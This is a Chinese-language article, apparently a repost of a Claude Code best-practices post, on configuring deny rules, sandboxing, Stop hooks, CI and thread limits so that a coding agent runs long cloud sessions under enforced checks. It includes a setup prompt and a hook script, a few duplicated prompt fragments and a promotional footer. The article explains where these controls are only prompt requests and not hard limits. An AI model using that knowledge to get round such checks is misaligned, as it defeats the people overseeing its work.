仓库中的拒绝规则和 Hook

有

有

没有

仓库中的 Skills

有

有

通常有

PR 上的 CI

有

有

有

这意味着，云端线程不能完全依赖仓库中的拒绝规则和 Hook。项目指令需要说明完成标准和禁止修改的内容，而 CI 必须承担最终拦截职责。

项目指令还应被视为提示词，而不是强制权限。

## 4.3　通过计划或事件启动会话

有些任务不需要人工发送第一条消息。

例如：

-

每天定时检查失败构建。

-

新 PR 创建后自动运行审查。

-

夜间任务失败后通过 API 启动修复会话。

-

在 Slack 线程中直接触发 Claude。

可以使用计划任务处理时间或事件触发的工作，也可以使用 Claude Tag 处理从 Slack 开始的任务。

在终端运行：

-

```
`/schedule`
```

Claude 会引导完成配置。具体可用性取决于当前套餐和功能开放状态。

## 4.4　控制线程数量与执行边界

线程从默认分支启动，因此应先合并 scripts/check.sh 和 verify Skill。

-
-
-
-

```
`这个项目用于[项目范围及对应仓库]。``当 scripts/check.sh 通过，并且你已经遵循 .claude/skills/verify/SKILL.md 时，任务才算完成。汇报结果时请附上输出。``[这些测试和文件]禁止修改，因为它们决定检查是否通过。如果其中某个文件看起来有问题，或者你无法访问所需内容，请停止并说明阻塞原因，不要绕过它。``在[任何会让内容离开仓库的操作，例如部署或发送消息]之前，先询问我。完成后创建 PR。`
```

-

```
`件看起来有问题，或者你无法访问所需内容，请停止并`
```

-
-
-
-
-

```
`以下是需要完成的工作：``1. [任务及原因]。当[检查]通过时完成。``2. [任务及原因]。当[检查]通过时完成。它依赖第一项任务，因此需要等第一项合并后再开始。``请提出线程方案，并等待我确认。``最多同时运行三个线程，不要同时运行两个会修改相同文件的线程。如果某个线程汇报时没有附上检查输出，让它返回补充。`
```

-
-
-

```
`等第一项合并后再开始。``请提出线程方案，并等待我确认。``最多同时运行三个线程，不要同时运行两个会修改相同文件的线程。如果某个线程汇报时没有附上检查输出，让它返回补充。`
```

还需要注意：

-

每个线程都是完整会话，会消耗相应用量。

-

主会话与线程可以使用不同模型。

-

云端线程可能访问账号中的 Connector。

-

线程请求权限后，会等待人工处理。

-

“最多三个线程”只是提示词要求，不是硬性系统限制。

-

如果需要拒绝规则和 Hook 强制生效，可以选择在本机运行线程。

# 5　落地：把更大的任务交给 Claude

## 5.1　从人工操作到模型、Harness 与环境

过去的最佳实践并没有消失，只是执行者发生了变化：

过去由开发者完成

现在主要由谁承担

引导任务

模型

批准普通操作

自动模式

拒绝危险操作

拒绝规则和运行环境

检查结果

测试、Hook、CI 和独立审查者

启动会话

开发者或主会话

开发者的核心职责变成：

-

定义完成标准。

-

设计无法绕过的检查。

-

配置最小权限环境。

-

审查关键测试。

-

保护分支和部署路径。

-

处理真正需要业务判断的问题。

### 5.2　一键检查并配置当前仓库

可以从仓库根目录运行下面的提示词，让 Claude 先检查现状，再协助补齐配置：

-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-
-

```
`# 为长时间运行的会话配置这个仓库``
``我希望在云会话中交给你一项大型任务，让它持续运行，并信任最终返回的 PR。``
``当我们确认需要修复的差距已经提交到新分支、你已经向我展示检查确实有效，并且我拿到一份仍需亲自完成的事项清单时，任务完成。``
``## 良好配置的标准``
``请把这些要求映射到我的技术栈。Claude Code 变化很快，请根据我的版本和 Claude Code 文档逐项检查配置。如果文档与下面的清单不一致，以文档为准，并告诉我。``
``1. **指令。**CLAUDE.md 只包含你无法从代码中看出的信息，以及运行测试的命令。不要介绍目录，不要使用全大写强调，每条规则都要说明原因。不能违反的规则应改成拒绝规则、Hook 或 CI 检查。``
``2. **自动模式。**旧的允许规则会跳过分类器，因此应删除不再需要的规则。我信任的仓库和主机应写入 ~/.claude/settings.json 的 autoMode.environment，并保留 "$defaults"。它不会从仓库读取，也不会进入云端。``
``3. **拒绝规则。**在 .claude/settings.json 中为无法撤销的操作配置规则：为每个被忽略且包含密钥的文件添加 Read 规则；为丢弃未提交工作、合并、发布、部署或删除数据的命令添加 Bash 规则。主目录中的密钥应在个人设置中添加 Read 规则。Bash 规则只匹配命令文本。``
``4. **沙箱。**在个人设置中，将 sandbox.enabled 和 failIfUnavailable 设为 true，将 allowUnsandboxedCommands 和 autoAllowBashIfSandboxed 设为 false，并在 sandbox.credentials.envVars 中为 Shell 里的每个 Token 添加 deny 项。测试需要先拥有使用假值的独立环境文件。测试运行器永远不能加入 excludedCommands。原生 Windows 跳过此项。``
``5. **云端环境。**使用 Limited 网络访问，只开放必要域名；安装脚本控制在五分钟以内；环境变量只放测试值；真实密钥只能作为网络密钥，并采用最小权限范围。``
``6. **检查。**为第一个任务编写验收测试，并在修改代码前交给我审查；在 .claude/skills/verify/SKILL.md 中编写真正运行项目的 Skill；编写 scripts/check.sh，使其能够在 Ubuntu 上从全新克隆运行，自行启动服务，保持快速，并在任何检查失败时以错误状态退出。``
``7. **Stop Hook。**在 .claude/settings.json 中配置 Stop 命令 Hook，使用 "command": "bash" 和 "args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]，并原样复制本提示词末尾的脚本。通过 Edit 拒绝规则保护 Hook 目录、设置文件、check.sh 和验收测试。``
``8. **CI。**在每个 PR 上运行 check.sh，并运行对 Hook 来说太慢的检查。CODEOWNERS 列出所有决定检查是否通过的文件以及高风险路径。默认分支必须要求 PR、按名称指定 CI Job、Code Owner 审查（独立开发除外）、解决所有对话并保持分支最新，对管理员同样生效。部署密钥放在只有默认分支可以使用的 GitHub Environment 中。``
``9. **审查。**在 PR 上启用 Claude 审查器，并提供简短的 REVIEW.md，说明这里什么叫失败，要求提供文件和代码行作为证据，跳过 CI 已检查的内容，并最多报告五个 Nit。在 Team 或 Enterprise 中，可以使用 Claude Ship；Approvals 先使用观察模式，把策略文件加入 CODEOWNERS，并确保有一条规则明确指定 Code Review。``
``10. **Projects。**云端线程不会加载仓库的拒绝规则或 Hook，因此项目指令必须说明完成标准和禁止修改的内容，其余问题必须由 CI 捕获。``
``## 工作方式``
``**先检查。**检查我的 Claude Code 版本、CLAUDE.md 文件、规则、Skills、Hooks、.claude/settings.json、测试和 CI 的运行方式、CODEOWNERS，以及默认分支规则。使用 gh 时只进行只读操作。``
``某些文件可能包含密钥，我不希望它们进入这份会话记录。不要打开 ~/.claude.json 和我的 .env 文件。对于 ~/.claude/settings.json 和 .claude/settings.local.json，使用 jq 列出键并统计规则数量。``
``用一张简短表格说明上述十项中，我已经有什么、缺少什么、哪些不适用，并告诉我风险最高的三个差距及其原因。``
``**询问无法确认的信息。**每次只问一个问题，并给出你的最佳推测，包括：我使用什么套餐、哪些操作无法撤销、哪些路径风险较高、谁负责审查、合并或评论是否可以触发部署，以及我希望首先交出哪项任务、它怎样才算完成。``
``然后提出应该修复和应该跳过的内容。一个我能理解的小型配置，比一个完整但复杂的配置更好。``
``**在新分支上修复。**优先处理风险最高的问题，开始前确认我没有未提交的修改。``
``每处修改都用两句话告诉我它能防住什么，向我展示 Diff，并在我同意后提交。``
``最后再通过一次编辑统一添加拒绝规则，因为它们会立即生效，也可能阻止你自己的修改。``
``推送、GitHub 设置和我的个人设置文件由我自己处理，你只需提供配置片段或步骤。如果某项操作被阻止，告诉我应该怎么做，不要绕过限制。``
``**向我证明它有效。**在临时目录中创建一个全新克隆，确保其中没有任何被 Git 忽略的文件。``
``设置 CLAUDE_CODE_REMOTE=true，并把 CLAUDE_PROJECT_DIR 指向该克隆，亲自运行 on-stop.sh 两次：一次保持原样，一次故意弄坏一个测试。``
``向我展示输出和退出码，应该依次为 0 和 2，完成后删除 /tmp/check.tries。``
``只使用假密钥，不要执行任何真正发布、推送或部署的操作。如果我不是在 Ubuntu 上，请改为给我一个用于云端会话的验证提示词。``
``**最后告诉我接下来需要做什么。**包括我应该亲自运行的命令，例如 /doctor prompt-audit、/permissions、/auto-mode-setup 和 /install-github-app；需要在 GitHub 和 claude.ai 上完成什么设置；云端环境的配置值；第一个任务使用的 prompt.txt；如果我有 Projects，还包括项目指令。同时告诉我哪些内容你无法验证。``
``## Hook 脚本``
``~~~bash``#!/bin/bash``# .claude/hooks/on-stop.sh``
``# 只在云端会话中执行``[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0``
``cd "$CLAUDE_PROJECT_DIR" || exit 2``
``# 检查通过，Claude 可以停止``if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then``  rm -f /tmp/check.tries``  exit 0``fi``
``# 三次尝试后仍然失败，让 Claude 停止``echo try >> /tmp/check.tries``if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then``  rm -f /tmp/check.tries``  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'``  exit 0``fi``
``# 向 Claude 展示失败内容，并让它返回修复``echo "scripts/check.sh failed:" >&2``tail -n 80 /tmp/check.log | tail -c 8000 >&2``echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2``echo "Checks failed"``exit 2``~~~`
```

## 5.3　验证配置并持续交出下一项工作

配置完成后，不要马上交给 Claude 一个大型生产任务。建议按以下顺序验证：

-

故意制造一个失败测试，确认 Stop Hook 会让 Claude 返回修复。

-

创建一个无法通过 CI 的 PR，确认分支规则确实阻止合并。

-

检查 Claude 是否无法读取 .env、SSH 密钥和不必要的环境变量。

-

在全新克隆中运行测试，确认不依赖本机隐含状态。

-

检查云端环境的网络域名、密钥权限和 Connector。

-

先交付一个边界清晰的小任务，观察它仍在哪些环节需要人工介入。

每次发现新的阻塞点，就继续判断它应该由模型、Harness 还是运行环境承担。

最终目标不是让 Claude 在无人约束的情况下运行，而是让它在清晰的完成标准、确定性的安全边界和可重复验证的流程中，独立承担更大的任务。

-
-

```
`原文地址：``https://claude.dev/blog/rethinking-claude-code-best-practices/`
```

AITutor 福利：AITutor 每个人的 AI 原生学习伙伴，业界最丰富 AI 实践和案例，4600+ 门多模态 AI 课程、7×24 小时 AI 导师已全面开放，快来免费体验吧。

-

打开 AITutor，新一代 AI 原生学习伙伴：www.aiaitutor.com

-

在首页输入「你想学习的AI知识点」，就能看到更详细、更丰富的案例

-

包含图文、视频、播客、闪卡、代码、测验等 9 种学习模态

扫码直达官网：

![AITutor 官网二维码](https://mmbiz.qpic.cn/mmbiz_png/AfenQl31KSl6ygicb8XDGrAhyEcxua8DDTuhwc87huGeoPuTt6oQoZczEOw3IUwPicvFKgFIjSoMZs33iccqWwfTszxBeXymMa1KibmtQBAeiaLs/640?wx_fmt=png&from=appmsg&watermark=1&tp=webp&wxfrom=5&wx_lazy=1#imgIndex=1)

六、加我微信

扫码加我👇有很多不方便公开发公众号的我会直接分享在朋友圈，欢迎你扫码加我个人微信来看👇

![图片](https://mmbiz.qpic.cn/mmbiz_jpg/9TPn66HT932CA5vRKoEicwdIRpxfia2HPNKQIQ2zDewhkTg0AvajwLYcvlsJC3Dsa28Gjq3wIVpPichA8loOTfPRw/640?wx_fmt=other&from=appmsg&wxfrom=5&wx_lazy=1&wx_co=1&tp=webp)

加星标★，不错过每一次更新！

⬇戳”阅读原文“，立即体验 AITutor
